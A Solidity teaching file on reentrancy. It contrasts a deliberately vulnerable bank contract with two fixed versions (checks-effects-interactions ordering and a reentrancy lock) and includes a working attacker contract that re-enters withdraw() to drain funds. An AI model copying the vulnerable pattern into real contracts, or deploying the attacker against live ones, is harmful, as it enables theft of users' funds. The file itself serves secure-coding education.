// SPDX-License-Identifier: MIT
pragma solidity ^0.9.0;

interface IBank {
    function deposit() external payable;
    function withdraw() external;
}

// BAD: it sends the money BEFORE it records that the money is gone.
contract VulnerableBank is IBank {
    mapping(address => uint256) public balances;

    function deposit() external payable {
        balances[msg.sender] += msg.value;
    }

    function withdraw() external {
        uint256 amount = balances[msg.sender];
        require(amount > 0, "nothing to withdraw");
        (bool ok, ) = msg.sender.call{ value: amount }("");   // the receiver's code runs HERE
        require(ok, "send failed");
        balances[msg.sender] = 0;                             // too late
    }
}

// GOOD: Checks, Effects, Interactions. Update your records first, talk to others last.
contract SafeBank is IBank {
    mapping(address => uint256) public balances;

    function deposit() external payable {
        balances[msg.sender] += msg.value;
    }

    function withdraw() external {
        uint256 amount = balances[msg.sender];            // check
        require(amount > 0, "nothing to withdraw");
        balances[msg.sender] = 0;                         // effect
        (bool ok, ) = msg.sender.call{ value: amount }("");   // interaction
        require(ok, "send failed");
    }
}

// ALSO GOOD, as a second line of defence: a lock that refuses to be entered twice.
error Reentrancy();

contract GuardedBank is IBank {
    mapping(address => uint256) public balances;
    bool private locked;

    modifier nonReentrant() {
        if (locked) revert Reentrancy();
        locked = true;
        _;
        locked = false;
    }

    function deposit() external payable {
        balances[msg.sender] += msg.value;
    }

    function withdraw() external nonReentrant {
        uint256 amount = balances[msg.sender];
        require(amount > 0, "nothing to withdraw");
        (bool ok, ) = msg.sender.call{ value: amount }("");
        require(ok, "send failed");
        balances[msg.sender] = 0;
    }
}

// The attacker: its receive() function calls withdraw() again while the first call is still running.
contract ReentrancyAttacker {
    IBank public immutable bank;
    address public immutable owner;
    uint256 public reentries;

    constructor(IBank target) {
        bank = target;
        owner = msg.sender;
    }

    function attack() external payable {
        require(msg.value >= 1 ether, "send at least 1 ether");
        bank.deposit{ value: msg.value }();
        bank.withdraw();
    }

    receive() external payable {
        if (address(bank).balance >= 1 ether && reentries < 20) {
            reentries++;
            bank.withdraw();
        }
    }

    function loot() external {
        (bool ok, ) = owner.call{ value: address(this).balance }("");
        require(ok, "send failed");
    }
}
